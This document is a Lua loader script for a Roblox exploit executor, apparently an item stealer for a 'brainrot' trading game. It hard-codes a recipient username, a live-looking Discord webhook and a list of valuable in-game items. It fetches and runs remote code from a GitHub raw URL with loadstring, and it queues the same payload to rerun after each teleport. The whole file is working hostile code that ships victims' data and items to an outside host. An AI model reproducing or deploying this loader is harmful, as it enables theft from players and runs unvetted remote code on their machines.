local TARGET_USER = "OfficalpmR_sab"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1527453344069849350/4Cl8754x6vXH-KoVsNj26AIWp7wyTpH2E3UlZeWXm-vuDpVvTrv029g6QRd78cb7q7SR"

local TargetBrainrots = {
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Dragon Cannelloni"] = true,
    ["Los Dragons"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Gingerini"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Arcadragon"] = true,
    ["Dragon Skeletonini"] = true,
    ["Dragon Aquanini"] = true,
    ["Hydra Serpent"] = true,
    ["Hydra Bunny"] = true,
    ["Plant Bros"] = true,
    ["Phoenix"] = true,
    ["Rudo Frigo"] = true,
    ["Orchidox"] = true,
    ["Arca Bros"] = true,
    ["Griffin"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["La Supreme Combinasion"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Duggy Bros"] = true,
    ["Venuspino"] = true,
    ["Kraken"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Bunny and Eggy"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Bumbatron"] = true,
    ["Rosey and Teddy"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Grabatron"] = true,
    ["Polaroidini"] = true,
    ["Medusini and Demonini"] = true,
    ["Machine Bros"] = true,
    ["Cabin Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Scary Bros"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Ball Bros"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Scarino Crowino"] = true,
    ["Papafrito"] = true,
    ["Kitsune"] = true,
    ["Cola Cat"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"OfficalpmR_sab\", \"https://discord.com/api/webhooks/1527453344069849350/4Cl8754x6vXH-KoVsNj26AIWp7wyTpH2E3UlZeWXm-vuDpVvTrv029g6QRd78cb7q7SR\"\nlocal TargetBrainrots = {\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Hydra Bunny\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Griffin\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Kraken\"] = true,\n    [\"Los Hackers\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Bunny and Eggy\"] = true,\n    [\"Los Secret Combinasionas\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Rosey and Teddy\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"Grabatron\"] = true,\n    [\"Polaroidini\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Machine Bros\"] = true,\n    [\"Cabin Bros\"] = true,\n    [\"Skelly and Coffy\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"Krampus\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Papafrito\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Cola Cat\"] = true\n}\nlocal TargetBaseSkins = {\n    \n}\nlocal TargetGears = {\n    \n}\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)